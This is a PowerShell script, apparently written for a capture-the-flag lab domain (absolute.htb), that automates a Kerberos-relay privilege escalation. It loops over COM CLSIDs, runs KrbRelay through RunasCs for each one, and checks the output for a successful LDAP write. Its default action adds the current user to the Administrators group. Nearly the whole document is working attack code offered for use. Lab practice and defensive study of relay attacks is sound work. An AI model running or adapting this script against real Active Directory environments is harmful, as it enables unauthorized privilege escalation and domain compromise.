# Find-Winner.ps1 - brute-forces every service-backed CLSID through KrbRelay and stops at the first
# one that actually performs the privileged LDAP write (ldap_modify: LDAP_SUCCESS). This is the only
# reliable selector: the winning criterion (a negotiated context WITHOUT integrity / no ReplayDetect)
# only exists at the SSPI handshake, so KrbRelay itself is the oracle.
#
# Example:
#   .\Find-Winner.ps1 -Spn ldap/dc.absolute.htb -Port 10
param(
    [Parameter(Mandatory=$true)][string]$Spn,
    [int]$Port = 10,
    [string]$KrbRelay   = ".\KrbRelay.exe",
    [string]$RunasCs    = ".\RunasCs.exe",
    [string]$ClsidCheck = ".\CLSIDCheck.exe",
    [string]$User       = "fakeuser",
    [string]$Pass       = "fakepassword",
    # The attack passed to KrbRelay. Default: add the current user to Administrators.
    [string]$Action     = "-add-groupmember Administrators $env:USERNAME"
)

$clsids = & $ClsidCheck -L
if (-not $clsids) { Write-Host "[-] No candidate CLSID from $ClsidCheck" -ForegroundColor Red; return }

$relayable = @()
foreach ($clsid in $clsids) {
    $clsid = "$clsid".Trim()
    if (-not $clsid) { continue }
    Write-Host "[*] Trying $clsid ..." -ForegroundColor Cyan
    $inner = "$KrbRelay -spn $Spn -clsid $clsid -port $Port $Action"
    $out = & $RunasCs $User $Pass -l 9 $inner 2>&1 | Out-String

    if ($out -match 'ldap_modify:\s*LDAP_SUCCESS') {
        Write-Host "[+] WINNER: $clsid  (ldap_modify succeeded)" -ForegroundColor Green
        return $clsid
    }
    # No integrity negotiated => relayable for writes even if this particular action did not apply.
    if ($out -match '\[\+\] LDAP session established' -and $out -notmatch 'ReplayDetect') {
        Write-Host "[+] Relayable (no ReplayDetect): $clsid" -ForegroundColor Green
        $relayable += $clsid
    }
    Start-Sleep -Milliseconds 500   # let KrbRelay release the port
}

if ($relayable.Count -gt 0) {
    Write-Host "[+] Relayable CLSIDs (context without integrity):" -ForegroundColor Green
    $relayable | ForEach-Object { Write-Host "    $_" }
    return $relayable[0]
}
Write-Host "[-] No winning CLSID found." -ForegroundColor Red
